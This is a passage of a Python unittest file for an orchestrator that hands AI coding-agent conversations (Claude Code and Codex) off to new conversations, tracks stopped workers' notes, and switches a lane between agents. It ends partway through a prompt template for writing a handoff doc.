        self.assertEqual(self.mine._listen_wait(), (0, True, True))
        self.assertTrue(self.mine._moment())
        self.assertEqual(self.owner.calls, [True])

    def test_a_refused_doc_with_stopped_workers_waiting_is_looked_for_again_by_time_after_2_5_10_then_30_minutes(self):
        note = self.root / "worker-a.md"
        note.write_text("A note.\n")
        notes = [self.note("k1", "alpha", int(self.wall[0]) - 60, note)]
        refused = acp.AcpError("the agent refused the request: Internal error: something broke",
                               code=acp.INTERNAL_ERROR, said="Internal error: something broke")
        self.report(150000)
        self.owner.record.update("demo", handoff={"stage": "due", "since": int(self.wall[0]), "doc": None, "tries": 0,
                                                  "notes": notes})
        for tries, minutes in enumerate((2, 5, 10, 30, 30), 1):
            self.client.errors = [refused]
            self.assertEqual(self.mine._listen_wait(), (0, True, True))
            self.assertTrue(self.mine._moment())
            self.assertEqual((self.stage()["stage"], self.stage()["tries"]), ("due", tries))
            self.assertEqual(self.mine._look_at, self.mono[0] + minutes * 60)       # looked for again, with no card
            self.tick(minutes * 60 - 1)
            self.assertNotEqual(self.mine._listen_wait(), (0, True, True))
            self.tick(1)
        self.assertEqual(len(self.client.sent), 5)

    def test_a_refused_doc_with_no_stopped_worker_waiting_is_tried_again_at_the_next_stretch_of_work_as_before(self):
        self.report(150000)
        self.owner.record.update("demo", handoff={"stage": "due", "since": int(self.wall[0]), "doc": None, "tries": 0})
        self.client.errors = [acp.AcpError("the agent refused the request: Internal error: something broke",
                                           code=acp.INTERNAL_ERROR, said="Internal error: something broke")]
        self.assertTrue(self.mine._moment())
        self.assertEqual(self.stage()["stage"], "due")
        self.assertIsNone(self.mine._look_at)       # nobody waits, and each try costs a turn
        self.tick(30 * 60)
        self.assertEqual(self.mine._listen_wait(), (lanes.WAIT_SECONDS, False, True))

    # -- an agent brought back while its workers were being stopped is told of the handoff, not to carry them on
    def test_a_conversation_brought_back_mid_stop_is_told_of_the_handoff_and_the_notes_and_judges_each_worker(self):
        note = self.root / "worker-a.md"
        self.winding([self.note("k1", "alpha", int(self.wall[0]) - 60, note)], late=False)
        claude, _ = self.claude_lane({})
        workers = [{"card": "m1", "name": "alpha", "id": "a1", "call": "toolu_w1"},
                   {"card": "m1", "name": "beta", "id": "a2", "call": "toolu_w2"}]
        self.assertIsNone(claude._cut_off_handoff([], "m1"))
        handoff = claude._cut_off_handoff(workers, "m1")
        self.assertIsNotNone(handoff)
        notes, day, minutes = handoff
        self.assertEqual(minutes, 10)
        self.assertEqual([(n[0], n[1], n[2]) for n in notes[:1]], [("alpha", "m1", str(note))])
        self.assertEqual(notes[1][:2], ("beta", "m1"))
        self.assertTrue(notes[1][2].startswith(str(self.mine.handoffs)), notes[1])
        self.assertEqual([n[3] for n in notes], [False, False])
        recorded = {one["name"]: one for one in self.stage()["notes"]}
        self.assertEqual(recorded["beta"]["path"], notes[1][2])             # the new note is kept in the record
        self.assertEqual({one["told"] for one in self.stage()["notes"]}, {int(self.wall[0])})
        text = lanes.cards.workers_cut_off_text("m1", workers, "claude", handoff=handoff)
        self.assertIn("workers you started for card m1 were running", text)
        self.assertIn("- alpha (agent ID a1)", text)
        self.assertIn("This conversation is due for a handoff", text)
        self.assertIn("- alpha, for card m1: %s (not written yet)" % note, text)
        self.assertIn("created: %s" % day, text)
        # a worker it let run on to finish may be carried on, by the usual rules; every other one stays stopped
        self.assertIn("- A worker you let run on, expecting it to finish within 10 minutes: you may carry it on", text)
        self.assertIn("- Every other worker: leave it stopped and start no new worker in its place. If its note is "
                      "not written yet, write it now", text)
        self.assertIn("To carry a worker on:\n- If you stopped it yourself", text)
        self.assertIn("SendMessage", text)
        self.assertNotIn("For each worker in the list:", text)
        self.assertIn("The handoff doc is asked for once no worker runs.", text)
        # the worker's later run, the one carried on, is the same worker: told when this message told it
        record = {one["name"]: one for one in self.stage()["notes"]}
        self.assertEqual(record["beta"]["id"], "a2")
        claude._workers["toolu_resumed"] = {"name": "alpha", "tag": None, "id": "a1"}
        self.assertFalse(claude._winding_late())
        # a conversation whose handoff is not winding is told as before
        self.owner.record.update("demo", handoff={"stage": "due", "since": 1, "doc": None, "tries": 0})
        self.assertIsNone(claude._cut_off_handoff(workers, "m1"))
        self.assertIn("SendMessage", lanes.cards.workers_cut_off_text("m1", workers, "claude"))


# -- the message with no card that wakes a conversation after its handoff, with a scripted client --------------

class TagClient:
    """What the list of cards with work running and late work ask of an agent's client: the turn each open tool
    call was started in (tags), a call's title, and whether a cycle of the agent's own is open (none is: a stop is
    kept only inside one, lanes.Orchestrator._stopped)."""

    def __init__(self):
        self.tags = []

    def open_call_tags(self, workers=True):
        return list(self.tags)

    def title(self, ident):
        return "a command"

    def cycle_open(self):
        return False


class NoCard(unittest.TestCase):
    """The wake's turn holds no card (Orchestrator._wake_up): what it starts never names one, for Codex too, whose
    commands may run on after their turn."""

    def setUp(self):
        self.root = Path(tempfile.mkdtemp(prefix="operator-handoff-nocard-", dir="/tmp")).resolve()
        self.addCleanup(shutil.rmtree, self.root, True)
        self.owner = Owner(self.root)
        project = self.root / "demo"
        project.mkdir()
        self.mine = lanes.Orchestrator(self.owner, "demo", "codex", "gpt-6-astra-xhigh-irm-06-1", "", str(project),
                                       "demo")
        self.mine.table = {"codex": {"late_work": lanes.agents.LATE_WAKE}}
        self.mine.client = TagClient()
        self.woken = lanes._Hand({"box": None}, None, "the message that wakes it")
        self.card = lanes._Hand({"box": "c1"}, None, "a message about a card")

    def test_a_command_of_the_wake_turn_still_running_after_it_turns_no_card_green(self):
        self.mine.client.tags = [self.woken, self.card]
        self.assertEqual(self.mine.live_cards(), {"c1"})
        self.mine.client.tags = [self.woken]
        self.assertEqual(self.mine.live_cards(), set())

    def test_work_of_the_wake_turn_that_ends_after_it_is_told_on_no_card_not_even_the_last_one(self):
        self.mine._last_card = "c1"
        told = []
        self.mine._wake = lambda: told.append(True)
        self.mine._late({"toolCallId": "t1", "title": "a long build", "status": "completed"}, self.woken)
        self.assertEqual((self.mine._late_work, self.mine._late_gathering), ([], False))
        self.assertEqual(self.mine.live_cards(), set())
        self.assertTrue(any("in a message with no card ended after its turn" in n for n in self.owner.notes))
        time.sleep(0.2)
        self.assertEqual(told, [])
        # guard: work of a card's turn is gathered and told as before
        self.mine._late({"toolCallId": "t2", "title": "a build", "status": "completed"}, self.card)
        self.assertEqual(self.mine._late_work, [("c1", "a build", "completed")])
        self.assertTrue(until(lambda: told == [True], 5))


class CodexStopped(unittest.TestCase):
    """A Codex subagent stopped for the handoff that left its note gets nothing posted on its card, as a Claude Code
    worker does (Orchestrator._worker_ended): a Codex subagent's end comes as late work (_late), which checks the note
    too."""

    def setUp(self):
        self.root = Path(tempfile.mkdtemp(prefix="operator-handoff-codexstop-", dir="/tmp")).resolve()
        self.addCleanup(shutil.rmtree, self.root, True)
        self.owner = Owner(self.root)
        project = self.root / "demo"
        project.mkdir()
        self.note = self.root / "worker-1.md"
        self.note.write_text("where the work is\n")
        self.mine = lanes.Orchestrator(self.owner, "demo", "codex", "gpt-6-astra-xhigh-irm-06-1", "", str(project),
                                       "demo")
        self.mine.table = {"codex": {"late_work": lanes.agents.LATE_WAKE}}
        self.mine.client = TagClient()
        self.card = lanes._Hand({"box": "c1"}, None, "a message about a card")
        self.owner.record.put({"lane": "demo", "handoff": {
            "stage": "winding", "since": 1, "doc": None, "tries": 0, "late": False, "notes": [
                {"key": "thread T1", "card": "c1", "name": "beta", "path": str(self.note)},
                {"key": "thread T3", "card": "c3", "name": "gamma", "path": str(self.root / "worker-3.md")}]}})
        self.mine._wake = lambda: None

    @staticmethod
    def ended(thread):
        return {"sessionUpdate": "tool_call_update", "toolCallId": "call_" + thread, "status": "completed",
                "title": "Complete subagent", "rawInput": {"agentThreadId": thread, "agentPath": "/root/" + thread,
                                                           "activityKind": "completed"}}

    def test_a_subagent_stopped_for_the_handoff_that_left_its_note_has_nothing_told_or_posted(self):
        self.mine._late(self.ended("T1"), self.card)
        self.assertEqual((self.mine._late_work, self.mine._late_gathering), ([], False))
        self.assertTrue(any("stopped for the handoff left its note" in n for n in self.owner.notes), self.owner.notes)

    def test_a_subagent_with_no_note_is_told_of_as_before(self):
        self.mine._late(self.ended("T2"), self.card)
        self.assertEqual(self.mine._late_work, [("c1", "Complete subagent", "completed")])

    def started(self, thread):
        self.mine._record_workers = lambda reconcile=True: None
        self.mine._live = lambda: None
        self.mine._report_workers = lambda: None
        self.mine._worker_started("thread " + thread, {"name": "beta", "tag": self.card, "id": thread, "call": None,
                                                       "path": "/root/" + thread, "kind": "thread"})
        return self.mine._run_starts["thread " + thread]

    def written(self, at):
        self.note.write_text("where the work is\n")
        os.utime(self.note, (at, at))

    def test_a_subagent_run_again_after_its_note_was_written_is_told_of_as_before(self):
        # Codex keeps the thread for a later run (a followup the agent sent once the note was written): that run's end
        # is a result, as a Claude Code worker's later run, which has a key of its own, is
        self.written(time.time() - 60)
        self.started("T1")
        self.mine._late(self.ended("T1"), self.card)
        self.assertEqual(self.mine._late_work, [("c1", "Complete subagent", "completed")])

    def test_a_subagent_run_again_that_writes_its_note_again_has_nothing_told_or_posted(self):
        # carried on while its handoff was winding, it is asked to stop again, and writes its note again
        self.written(time.time() - 60)
        self.written(self.started("T1") + 1)
        self.mine._late(self.ended("T1"), self.card)
        self.assertEqual((self.mine._late_work, self.mine._late_gathering), ([], False))

    def test_a_subagent_that_writes_its_note_in_the_run_that_ends_has_nothing_told_or_posted(self):
        # the run the message to stop it reached (or carried on, when it had ended) writes the note, then ends
        self.note.unlink()
        self.written(self.started("T1") + 1)
        self.mine._late(self.ended("T1"), self.card)
        self.assertEqual((self.mine._late_work, self.mine._late_gathering), ([], False))

    def ends(self, thread, how):
        self.mine._worker_ended("thread " + thread, {"name": "beta", "tag": self.card, "task": None, "run": None,
                                                     "id": thread, "call": None, "path": "/root/" + thread,
                                                     "kind": "thread"}, how)
        return lanes._notes(self.owner.record.get("demo")["handoff"])

    def test_a_subagent_the_agent_stopped_before_it_wrote_its_note_is_named_as_stopped(self):
        # Codex's adapter ends a subagent the agent stopped as interrupted, cancelled or shut down, never as Claude
        # Code's stopped, so its note entry was not marked stopped and the doc message and the wake left it out
        for how in ("interrupted", "cancelled", "shutdown"):
            self.started("T3")
            notes = self.ends("T3", how)
            self.assertEqual([one.get("stopped") for one in notes], [None, True], how)
            self.assertEqual(lanes._note_list(notes), [("beta", "c1", str(self.note)), ("gamma", "c3", None)], how)
            # Codex keeps the thread for a later run: one that then ends on its own, its result told, is no stop
            self.started("T3")
            notes = self.ends("T3", "completed")
            self.assertEqual([one.get("stopped") for one in notes], [None, False], how)
            self.assertEqual(lanes._note_list(notes), [("beta", "c1", str(self.note))], how)

    def test_a_subagent_told_to_stop_whose_note_was_never_written_is_told_of_as_before(self):
        # the note's file is not there (T3): its end is posted as any worker's is, as for a Claude Code worker
        self.mine._late(self.ended("T3"), self.card)
        self.assertEqual(self.mine._late_work, [("c1", "Complete subagent", "completed")])


class ClaudeLaterRuns(unittest.TestCase):
    """A Claude Code worker stopped for the handoff that left its note gets nothing posted on its card, in whichever
    run of it the note was written (Orchestrator._worker_ended). A run the agent carries on with SendMessage, or one that
    takes a paused run's place, has a key of its own and the worker's ID, so its note is found by that ID (_note_for),
    and it counts only if it was written since that run started (_noted_in_run); a run that ends with no new note is
    a result, posted as any worker's is."""

    def setUp(self):
        self.root = Path(tempfile.mkdtemp(prefix="operator-handoff-claudelater-", dir="/tmp")).resolve()
        self.addCleanup(shutil.rmtree, self.root, True)
        self.owner = Owner(self.root)
        project = self.root / "demo"
        project.mkdir()
        self.note = self.root / "worker-1.md"
        self.mine = lanes.Orchestrator(self.owner, "demo", "claude", "claude-opus-5-5-xhigh-irm-06-1", "", str(project),
                                       "demo")
        self.mine.client = TagClient()
        self.card = lanes._Hand({"box": "c1"}, None, "a message about a card")
        self.owner.record.put({"lane": "demo", "handoff": {
            "stage": "winding", "since": 1, "doc": None, "tries": 0, "late": False, "notes": [
                {"key": "toolu_1", "card": "c1", "name": "beta", "path": str(self.note), "id": "a1", "told": 1},
                {"key": "toolu_3", "card": "c3", "name": "gamma", "path": str(self.root / "worker-3.md"), "id": "a3",
                 "told": 1}]}})
        self.mine._record_workers = lambda reconcile=True: None
        self.mine._live = lambda: None
        self.mine._report_workers = lambda: None
        self.mine._read_ref = lambda result: None
        self.mine._settle_ends = lambda: None

    def info(self, key, ident):
        return {"name": "beta", "tag": self.card, "id": ident, "task": ident, "run": "run-" + key, "call": "toolu_1",
                "path": None, "kind": "task", "prompt": None}

    def start(self, key, ident="a1"):
        """A run of the worker starts (a first run under the Agent call's key, a later one under a SendMessage
        call's); a time at or after its start."""
        self.mine._worker_started(key, self.info(key, ident))
        return time.time()

    def end(self, key, ident="a1", status="completed"):
        self.mine._worker_ended(key, self.info(key, ident), status)

    def written(self, at):
        self.note.write_text("where the work is\n")
        os.utime(self.note, (at, at))

    def posted(self):
        """The workers whose end waits to be posted: a pause's own result (the report handed back at the pause,
        _paused) is no end, and is looked at on its own."""
        return [one.key for one in self.mine._results if one.status != acp.PAUSED]

    def paused(self):
        return [one.key for one in self.mine._results if one.status == acp.PAUSED]

    def kept(self):
        return any("left its note, so nothing is posted" in n for n in self.owner.notes)

    def test_a_run_that_writes_its_note_under_its_own_key_has_nothing_posted(self):
        self.written(self.start("toolu_1") + 1)
        self.end("toolu_1")
        self.assertEqual(self.posted(), [])
        self.assertTrue(self.kept(), self.owner.notes)

    def test_a_worker_told_to_stop_whose_note_was_never_written_is_posted_as_before(self):
        self.start("toolu_3", "a3")
        self.end("toolu_3", "a3")
        self.assertEqual(self.posted(), ["toolu_3"])

    def test_a_worker_the_handoff_never_named_is_posted_as_before(self):
        self.written(time.time() - 60)      # the note of another worker, which ended before
        self.start("toolu_9", "a9")
        self.end("toolu_9", "a9")
        self.assertEqual(self.posted(), ["toolu_9"])

    def test_a_paused_run_the_agent_sent_on_to_write_its_note_has_nothing_posted(self):
        # the worker waits on background work and pauses; the agent has it write its note with SendMessage, a run
        # under a key of its own that takes the paused one's place
        self.start("toolu_1")
        self.end("toolu_1", status=acp.PAUSED)
        self.assertEqual(self.posted(), [])
        self.assertEqual(self.paused(), ["toolu_1"])        # its report, handed back before the note, is posted
        self.written(self.start("toolu_send") + 1)
        self.assertNotIn("toolu_1", self.mine._workers)
        self.end("toolu_send")
        self.assertEqual(self.posted(), [])
        self.assertTrue(self.kept(), self.owner.notes)

    def test_a_run_carried_on_after_its_note_that_stops_again_with_its_note_has_nothing_posted(self):
        # stopped for the handoff with its note, then carried on, its handoff still winding: asked to stop again, it
        # writes its note again in this run
        self.written(self.start("toolu_send") + 1)      # the first run's note file, written again in this run
        self.end("toolu_send")
        self.assertEqual(self.posted(), [])
        self.assertTrue(self.kept(), self.owner.notes)

    def test_a_run_carried_on_after_its_note_that_finishes_with_no_new_note_is_posted(self):
        # the note is from the run before: this run's end is the worker's result
        self.written(time.time() - 60)
        self.start("toolu_send")
        self.end("toolu_send")
        self.assertEqual(self.posted(), ["toolu_send"])
        self.assertFalse(self.kept(), self.owner.notes)

    def test_the_start_of_a_run_that_ended_is_not_kept(self):
        self.start("toolu_send")
        self.end("toolu_send")
        self.assertNotIn("toolu_send", self.mine._run_starts)

    def paused_with_its_note(self):
        """The worker writes its note and ends while a command of its own still runs: a pause, no end. The time
        a later run of it starts."""
        first = self.start("toolu_1")
        self.written(first + 1)
        self.end("toolu_1", status=acp.PAUSED)
        self.assertEqual(self.paused(), [])     # its note says it stopped: its report is not posted either
        return first + 60

    def test_the_wake_of_a_paused_run_that_left_its_note_has_nothing_posted(self):
        # the command ends and Claude Code wakes the worker in a run under the same key, which ends with no new note
        with mock.patch.object(lanes.time, "time", return_value=self.paused_with_its_note()):
            self.start("toolu_1")
        self.end("toolu_1")
        self.assertEqual(self.posted(), [])
        self.assertTrue(self.kept(), self.owner.notes)

    def test_a_paused_run_that_left_its_note_sent_on_by_the_agent_with_no_new_note_has_nothing_posted(self):
        # asked to stop now, the agent sends the paused worker on (SendMessage): the subagent's start takes the paused
        # run's place first (_subagent_started), then the run counts as a worker; it ends with its note as it was
        with mock.patch.object(lanes.time, "time", return_value=self.paused_with_its_note()):
            self.mine._subagent_started("toolu_send", self.info("toolu_send", "a1"))
            self.start("toolu_send")
        self.end("toolu_send")
        self.assertEqual(self.posted(), [])
        self.assertTrue(self.kept(), self.owner.notes)

    def test_a_run_carried_on_after_its_note_that_pauses_and_wakes_with_no_new_note_is_posted(self):
        # the note is from the run before: a pause keeps this run's start, so its real end is still a result
        self.written(time.time() - 60)
        at = self.start("toolu_send") + 60
        self.end("toolu_send", status=acp.PAUSED)
        with mock.patch.object(lanes.time, "time", return_value=at):
            self.start("toolu_send")
        self.end("toolu_send")
        self.assertEqual(self.posted(), ["toolu_send"])

    def notes_told(self):
        return lanes._note_list(lanes._notes(self.owner.record.get("demo")["handoff"]))

    def test_a_worker_stopped_before_its_note_then_carried_on_to_its_end_is_no_longer_named_as_stopped(self):
        # a quit cut it off while it was let run on (Claude Code then reports it stopped), and the agent carried it on:
        # it ended on its own and its result is posted, so the next conversation is not told to start it afresh
        self.start("toolu_3", "a3")
        self.end("toolu_3", "a3", status="stopped")
        self.assertEqual(self.notes_told(), [("gamma", "c3", None)])
        self.start("toolu_send", "a3")
        self.end("toolu_send", "a3")
        self.assertEqual(self.posted(), ["toolu_send"])
        self.assertEqual(self.notes_told(), [])


# -- the lane's switch to the other agent, with its parts scripted ---------------------------

class Switching(unittest.TestCase):
    """Lanes.switch_off, which the listen loop calls once the setting asks for the other agent and nothing of the
    agent runs, and the lane's start that picks an off conversation up for it (Lanes._bring_up); the agent, its
    switch doc and the end of its conversation are scripted."""

    def setUp(self):
        self.root = Path(tempfile.mkdtemp(prefix="operator-handoff-switching-", dir="/tmp")).resolve()
        self.addCleanup(shutil.rmtree, self.root, True)
        self.folder = self.root / "operator"
        self.folder.mkdir(mode=0o700)
        self.notes = []
        self.project = self.root / "demo"
        self.project.mkdir()
        self.lanes = lanes.Lanes(self.folder, "http://127.0.0.1:9", self.root / "agent.key", home=str(self.root),
                                 table={"claude": {"label": "Claude Code", "plan": "Claude", "limit_error": "claude"},
                                        "codex": {"label": "Codex", "plan": "ChatGPT", "limit_error": "codex"}},
                                 note=self.notes.append)
        self.lanes.setting = "gpt-6-astra"          # the setting asks for Codex, which this conversation is not on
        self.lanes.record.put({"lane": "demo", "name": "haiku-default-irm-06-1", "agent": "claude", "model": "Haiku 5.5",
                               "folder": str(self.project), "session": "s1", "state": "running", "introduced": True,
                               "follows": "", "usage": None, "working": [], "handoff": None})
        self.mine = lanes.Orchestrator(self.lanes, "demo", "claude", "haiku-default-irm-06-1", "", str(self.project), "demo")
        self.mine.client, self.mine._follows = Client(), ""
        self.lanes._running["demo"] = self.mine
        self.calls = []
        self.outcome = ("kept", str(self.root / "doc.md"), "the doc")
        self.during = {"stage": "writing", "since": 7, "doc": str(self.root / "doc.md"), "tries": 1,
                       "switch": "codex", "before": None}
        self.lanes.moved_off = lambda mine, agent: self.calls.append(("moved_off", agent)) or True
        self.lanes._doc_ended = lambda mine, path, text: self.calls.append(("doc_ended", path, text)) or True
        self.mine.write_switch_doc = self.writes
        self.mine._off_now = True               # what _follow's look for a quiet moment sets

    def writes(self, agent):
        self.calls.append(("write", agent))
        self.lanes.record.update("demo", handoff=dict(self.during))
        return self.outcome

    def record(self):
        return self.lanes.record.get("demo")

    def test_a_kept_doc_ends_the_conversation_for_it(self):
        self.assertTrue(self.lanes.switch_off(self.mine, "codex"))
        self.assertEqual(self.calls, [("write", "codex"), ("doc_ended", str(self.root / "doc.md"), "the doc")])
        self.assertTrue(self.mine._settling.acquire(blocking=False))        # the lock is let go

    def test_a_kept_doc_that_could_not_end_the_conversation_leaves_it_going_on_to_try_again(self):
        self.lanes._doc_ended = lambda mine, path, text: self.calls.append(("doc_ended",)) or False
        self.assertFalse(self.lanes.switch_off(self.mine, "codex"))
        self.assertEqual(self.calls, [("write", "codex"), ("doc_ended",)])

    def test_a_doc_already_kept_ends_the_conversation_for_it_with_no_new_turn(self):
        doc = self.root / "kept.md"
        doc.write_text(DOC)
        for stage in ("written", "fresh due"):
            with self.subTest(stage=stage):
                self.calls.clear()
                self.lanes.record.update("demo", handoff={"stage": stage, "since": 1, "doc": str(doc), "tries": 1})
                self.assertTrue(self.lanes.switch_off(self.mine, "codex"))
                self.assertEqual(self.calls, [("doc_ended", str(doc), DOC)])

    def test_a_kept_doc_that_is_gone_sends_the_handoff_back_to_due_and_a_new_switch_doc_is_written(self):
        self.lanes.record.update("demo", handoff={"stage": "written", "since": 1, "doc": str(self.root / "gone.md"),
                                                  "tries": 1})
        self.assertTrue(self.lanes.switch_off(self.mine, "codex"))
        self.assertEqual([c[0] for c in self.calls], ["write", "doc_ended"])
        self.assertTrue(any("its handoff doc gone.md is gone" in n for n in self.notes), self.notes)

    def test_a_failed_switch_doc_ends_the_agent_with_no_doc_and_records_the_setting(self):
        self.outcome = ("failed", "no file was written at the path its turn named")
        self.assertTrue(self.lanes.switch_off(self.mine, "codex"))
        self.assertEqual(self.calls, [("write", "codex"), ("moved_off", "codex")])
        self.assertEqual(self.record()["no_doc_for"], "gpt-6-astra")
        self.assertTrue(any("the other agent starts with no doc" in n for n in self.notes), self.notes)

    def test_a_plan_that_ran_out_is_handed_to_a_separate_agent_with_what_the_old_agent_said(self):
        self.lanes._elsewhere_doc = lambda mine, agent, words: self.calls.append(("elsewhere", agent, words)) or True
        self.outcome = ("out", "You've hit your limit · resets 3pm")
        self.assertTrue(self.lanes.switch_off(self.mine, "codex"))
        self.assertEqual(self.calls, [("write", "codex"), ("elsewhere", "codex", "You've hit your limit · resets 3pm")])
        # nothing is recorded here: the record still says writing, for the separate agent's step to read
        self.assertEqual((self.record().get("no_doc_for"), self.record()["handoff"]), (None, self.during))
        self.assertTrue(self.mine._settling.acquire(blocking=False))        # the lock is let go

    def test_a_separate_agents_step_that_could_not_end_the_old_agent_leaves_it_going_on(self):
        self.lanes._elsewhere_doc = lambda mine, agent, words: self.calls.append(("elsewhere",)) or False
        self.outcome = ("out", "You've hit your limit · resets 3pm")
        self.assertFalse(self.lanes.switch_off(self.mine, "codex"))
        self.assertFalse(self.mine._off_now)            # it takes cards again

    def test_a_turn_the_operators_end_or_the_program_cut_short_ends_nothing_here(self):
        self.outcome = None
        self.assertFalse(self.lanes.switch_off(self.mine, "codex"))
        self.assertEqual(self.calls, [("write", "codex")])

    def test_these_are_switched_as_before_with_no_doc(self):
        cases = {
            "no handoff goes ahead": lambda: setattr(lanes, "HANDOFF_GOES_AHEAD", False),
            "the conversation never got its first card": lambda: self.lanes.record.update("demo", introduced=False),
            "a conversation that has not answered its first card after a doc": lambda: setattr(
                self.mine, "_pending", {"session": "s2", "introduced": True, "handoff": None}),
            "it could not write the doc for this setting before": lambda: self.lanes.record.update(
                "demo", no_doc_for="gpt-6-astra"),
        }
        for name, change in cases.items():
            with self.subTest(name):
                self.setUp()
                with mock.patch.object(lanes, "HANDOFF_GOES_AHEAD", True):
                    change()
                    ahead = lanes.HANDOFF_GOES_AHEAD
                    self.assertTrue(self.lanes.switch_off(self.mine, "codex"))
                self.assertEqual(self.calls, [("moved_off", "codex")], ahead)
                self.assertIsNone(self.record().get("handoff"))

    def test_a_failure_for_another_setting_does_not_hold_this_one_back(self):
        self.lanes.record.update("demo", no_doc_for="gpt-6-luna")
        self.assertTrue(self.lanes.switch_off(self.mine, "codex"))
        self.assertEqual(self.calls[0], ("write", "codex"))

    def test_nothing_changes_while_the_quiet_watch_or_the_safe_moment_holds_the_agent(self):
        self.mine._settling.acquire()
        self.assertFalse(self.lanes.switch_off(self.mine, "codex"))
        self.assertEqual(self.calls, [])
        self.assertFalse(self.mine._off_now)            # it takes cards again, and the next listen call tries again

    def test_nothing_changes_for_an_agent_that_is_not_the_lanes_running_one_or_is_ending(self):
        self.lanes._running["demo"] = object()
        self.assertFalse(self.lanes.switch_off(self.mine, "codex"))
        self.assertFalse(self.mine._off_now)
        self.lanes._running["demo"] = self.mine
        self.mine._off_now = True
        self.mine.stopping.set()
        self.assertFalse(self.lanes.switch_off(self.mine, "codex"))
        self.assertEqual(self.calls, [])

    def test_a_pick_up_not_registered_yet_is_waited_for_and_one_that_never_is_not(self):
        self.lanes._running.clear()
        self.lanes._loading["demo"] = self.mine
        timer = threading.Timer(0.4, lambda: self.lanes._running.__setitem__("demo", self.mine))
        timer.start()
        self.addCleanup(timer.cancel)
        self.assertTrue(self.lanes.switch_off(self.mine, "codex"))
        self.assertEqual([c[0] for c in self.calls], ["write", "doc_ended"])
        self.calls.clear()
        self.lanes._running.clear()
        self.lanes._loading.clear()
        self.mine._off_now = True
        self.assertFalse(self.lanes.switch_off(self.mine, "codex"))
        self.assertEqual(self.calls, [])

    # -- the lane's start picks an off conversation up first
    def off(self, **fields):
        """The conversation is off, the setting asks for Codex, and the lane starts: what _bring_up did."""
        self.lanes._running.clear()
        self.lanes.record.update("demo", state="off", **fields)
        self.starts = []
        self.lanes._pick_up = lambda entry, real, project, top: self.starts.append(("pick_up", entry["agent"])) \
            or self.pick_up
        self.lanes._start = lambda lane, agent, model, real, project, previous=None: self.starts.append(
            ("start", agent, previous)) or {}
        self.lanes._bring_up("demo", str(self.project), "Demo")

    pick_up = True

    def test_an_off_conversation_is_picked_up_on_its_own_agent_first(self):
        self.off()
        self.assertEqual(self.starts, [("pick_up", "claude")])

    def test_a_conversation_the_agent_no_longer_knows_has_the_other_agent_start_with_no_doc(self):
        self.pick_up = False
        self.off()
        self.assertEqual(self.starts, [("pick_up", "claude"), ("start", "", None)])
        # the other agent's first reply says why there was no doc (Orchestrator._start reads this)
        self.assertEqual(self.record()["no_doc_why"], "its agent no longer knows its conversation")

    def test_an_off_conversation_picked_up_again_leaves_no_reason_for_a_missing_doc(self):
        self.off()
        self.assertIsNone(self.record().get("no_doc_why"))

    def test_a_pick_up_that_is_refused_has_the_other_agent_start_with_no_doc_and_posts_nothing(self):
        def refused(entry, real, project, top):
            raise lanes.Refusal("Claude Code is signed out", "sign-in")
        self.starts = []
        self.lanes._running.clear()
        self.lanes.record.update("demo", state="off")
        self.lanes._pick_up = refused
        self.lanes._start = lambda lane, agent, model, real, project, previous=None: self.starts.append(
            ("start", agent, previous)) or {}
        self.lanes._answer_refusal = lambda *a: self.starts.append("answer")
        self.lanes._bring_up("demo", str(self.project), "Demo")
        self.assertEqual(self.starts, [("start", "", None)])
        self.assertTrue(any("could not pick the conversation of lane demo up to write its handoff doc for the switch "
                            "(Claude Code is signed out); the other agent starts with no doc" in n
                            for n in self.notes), self.notes)
        self.assertEqual(self.record()["no_doc_why"],
                         "its conversation could not be picked up again: Claude Code is signed out")

    def test_these_off_conversations_start_the_other_agent_with_no_doc_without_being_picked_up(self):
        cases = {
            "the conversation never got its first card": ({"introduced": False}, True),
            "no handoff goes ahead": ({}, False),
            "the doc could not be written for this setting before": ({"no_doc_for": "gpt-6-astra"}, True),
            "the setting asks for its own agent": ({"follows": "gpt-6-astra", "agent": "codex"}, True),
        }
        for name, (fields, ahead) in cases.items():
            with self.subTest(name):
                self.setUp()
                with mock.patch.object(lanes, "HANDOFF_GOES_AHEAD", ahead):
                    self.off(**fields)
                if name == "the setting asks for its own agent":
                    self.assertEqual(self.starts, [("pick_up", "codex")])       # picked up as before: no switch
                else:
                    self.assertEqual(self.starts, [("start", "", None)])

    def test_a_failure_for_another_setting_still_has_an_off_conversation_picked_up(self):
        self.off(no_doc_for="gpt-6-luna")
        self.assertEqual(self.starts, [("pick_up", "claude")])

    def test_a_conversation_picked_up_after_the_setting_went_back_writes_the_doc_at_a_later_switch_to_it(self):
        self.lanes.setting = ""             # back to the setting the conversation follows, before the lane's next card
        self.off(no_doc_for="gpt-6-astra")
        self.assertEqual(self.starts, [("pick_up", "claude")])
        self.assertIsNone(self.record().get("no_doc_for"))      # the switch it had no doc for is over
        self.lanes.setting = "gpt-6-astra"
        self.lanes._running["demo"] = self.mine
        self.assertTrue(self.lanes.switch_off(self.mine, "codex"))
        self.assertEqual(self.calls[0], ("write", "codex"))


# -- the text the old agent is sent ------------------------------------------------------

GOLDEN_WITH = 'This message is from Facilitator\'s operator, not from a card. This conversation has used 75% of its context window, at or above the auto-handoff threshold of 67%, so the project\'s work moves to a new conversation, which starts from the handoff doc you write now. The new conversation receives the doc in its first message, beside the project\'s cards, and knows nothing else of this conversation. It is not given the project\'s earlier handoff docs either; they stay in the handoffs folder, which handover.md lists.\n\nYour code name is haiku-default-irm-06-1. Name yourself by it as the author in the doc\'s description, and name earlier conversations and workers by their code names (a worker\'s begins with its conversation\'s, as in claude-opus-5-5-xhigh-irm-15-1/claude-sonnet-5-5-xhigh-irm-15-2).\n\nFollow Facilitator\'s handoff instructions, which are in the file /s/handoff-instructions.md, to write the doc. Read that file first: it is Facilitator\'s own and is not a skill, so no skill of yours stands in for it. Write the doc to exactly this file, in this project\'s own handoffs folder, which Facilitator keeps for the project\'s handoff docs and which you can write in:\n\n/h/doc.md\n\n- Write that one file. It does not exist yet; do not choose another name or folder.\n- Start the doc with this YAML frontmatter. Keep "[[handover]]" in its links: handover.md, in the same folder, lists the project\'s handoff docs, and the operator adds this doc to it. Add a link in the same form for each other file the doc is directly about. Set importance to one of ultra high, very high, high, medium, low or very low, and description to one or two plain sentences saying what the doc covers.\n\n---\ntags:\nlinks:\n  - "[[handover]]"\ncreated: 20261106\nupdated: 20261106\nstatus: complete\nimportance:\ndescription:\n---\n\n- In this turn, post nothing on any card, start no worker or background command, and ask the person nothing: nothing you write here is posted. A step that needs the person\'s OK is asked on the project\'s newest free Omni ticket or a new one, and the turn waits for the answer.\n- Where Facilitator\'s handoff instructions, or anything you read for them, say to 